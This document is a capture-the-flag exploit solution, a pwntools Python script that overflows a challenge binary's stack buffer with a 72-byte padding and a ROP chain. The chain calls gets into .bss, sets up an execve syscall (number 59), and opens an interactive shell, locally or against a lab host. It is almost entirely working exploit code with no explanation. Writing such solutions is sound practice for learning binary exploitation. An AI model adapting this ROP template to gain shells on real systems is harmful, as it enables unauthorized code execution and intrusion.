# solution

```python
#!/bin/env python3

from pwn import *

"""
Initial Setup
"""
elf = ELF("./chall_patched")
HOST, PORT = '10.10.10.10', 1337
arch = "amd64"

context.binary = elf
context.arch = arch
context.terminal = ['tmux','splitw','-h']
p = None

convert = lambda x                  :x if type(x)==bytes else str(x).encode()
s       = lambda data               :p.send(convert(data))
sl      = lambda data               :p.sendline(convert(data))
sla     = lambda delim,data         :p.sendlineafter(convert(delim), convert(data), timeout=context.timeout)
ru      = lambda delims, drop=True  :p.recvuntil(delims, drop, timeout=context.timeout)
r       = lambda n                  :p.recv(n)
rl      = lambda                    :p.recvline()

gdbscript = '''

'''

def start():
    if args.GDB:
        return gdb.debug(elf.path, gdbscript=gdbscript)
    if args.REMOTE:
        return remote(HOST, PORT)
    else:
        return process(elf.path)

p = start()


"""
Script Goes Here
"""

pop_rdi_rbp = 0x4094d2
bss = elf.bss()
ret = 0x40101a
pop_rax = 0x4231bb
pop_rsi = 0x424666
pop_rdx = 0x413f47
syscall = 0x40d656

payload = b"A"*72
payload += p64(ret)
payload += p64(pop_rdi_rbp)
payload += p64(bss)
payload += p64(0)
payload += p64(elf.sym.gets)
payload += p64(pop_rax)
payload += p64(59)
payload += p64(pop_rdi_rbp)
payload += p64(bss)
payload += p64(0)
payload += p64(pop_rsi)
payload += p64(0)
payload += p64(pop_rdx)
payload += p64(0)
payload += p64(syscall)
sl(payload)
p.interactive()
```